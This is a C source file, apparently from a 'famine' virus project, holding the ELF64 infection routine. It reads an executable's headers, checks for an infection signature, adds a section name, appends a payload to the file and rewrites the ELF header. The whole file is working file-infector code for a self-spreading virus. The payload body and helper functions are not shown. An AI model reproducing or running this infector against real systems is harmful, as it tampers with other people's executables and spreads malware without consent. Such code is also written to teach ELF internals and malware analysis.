
#include "includes/famine.h"
#include "includes/elf.h"
#include "includes/linked_list.h"
#include "includes/lib.h"
#include "includes/files/file.h"

#include <linux/elf.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * @name   rewriteHeader
 * @brief  This function rewrite the ELF header using the Elf64_Ehdr header struct
 *         using the t_elf64 struct
 * @param  stream the stream where to write the new header
 * @param  info the t_elf64 struct where the new header is
 * @return The number of bytes written on succes or 0 if an error happen
 */
static size_t	rewriteHeader(FILE *stream, t_elf64 **info)
{
	size_t	written;

	if (!stream || !*info)
		return (0);
	if (fseek(stream, 0, SEEK_SET) != 0)
	{
		fprintf(stderr, "Error: Failed to go at the beginning of the file\n");
		return (0);
	}
	written = fwrite(&(*info)->header, sizeof(char), sizeof(Elf64_Ehdr), stream);
	if (ferror(stream) || written != sizeof(Elf64_Ehdr))
	{
		fprintf(stderr, "Error: Failed to write the new ELF header to the file\n");
		return (0);
	}
	return (written);
}

static bool	init_infection(FILE *stream, t_elf64 **info)
{
	bool	error = false;

	// Reading the ELF header
	freadFromBeginning(stream, 0, sizeof((*info)->header), &(*info)->header, &error);
	if (error)
		return (false);

	// Reading the ELF section header table
	(*info)->section_header = readHeaderTable(stream, sizeof(Elf64_Shdr), (*info)->header.e_shnum, (*info)->header.e_shoff);
	if (!(*info)->section_header)
		return (false);

	// Reading the ELF program header table
	(*info)->program_header = readHeaderTable(stream, sizeof(Elf64_Phdr), (*info)->header.e_phnum, (*info)->header.e_phoff);
	if (!(*info)->program_header)
		return (false);

	return (true);
}

void	infectElf64(FILE *stream, t_file *file)
{
	t_elf64	*st = file->info;

	// Get every information from the file
	if (!init_infection(stream, &st))
		goto epilogue;
	// Check if we have to infect the file
	else if (checkInfectionElf(stream, &st))
		goto epilogue;
	// Add our new section name on the .shstrtab section
	else if (!appendToshstr(stream, SIGNATURE, &st))
		goto epilogue;
	// Write our payload at the end of the file
	else if (!writePayload(stream, &st))
		goto epilogue;
	// Write the updated .shstrtab
	else if (!rewriteshtab(stream, &st))
		goto epilogue;
	// Write the new section header
	else if (!rewriteHeader(stream, &st))
		goto epilogue;

	// Destroy every file information gettered
	epilogue:
		if (st->program_header)
			destroyList(&st->program_header);
		if (st->section_header)
			destroyList(&st->section_header);
	return;
}
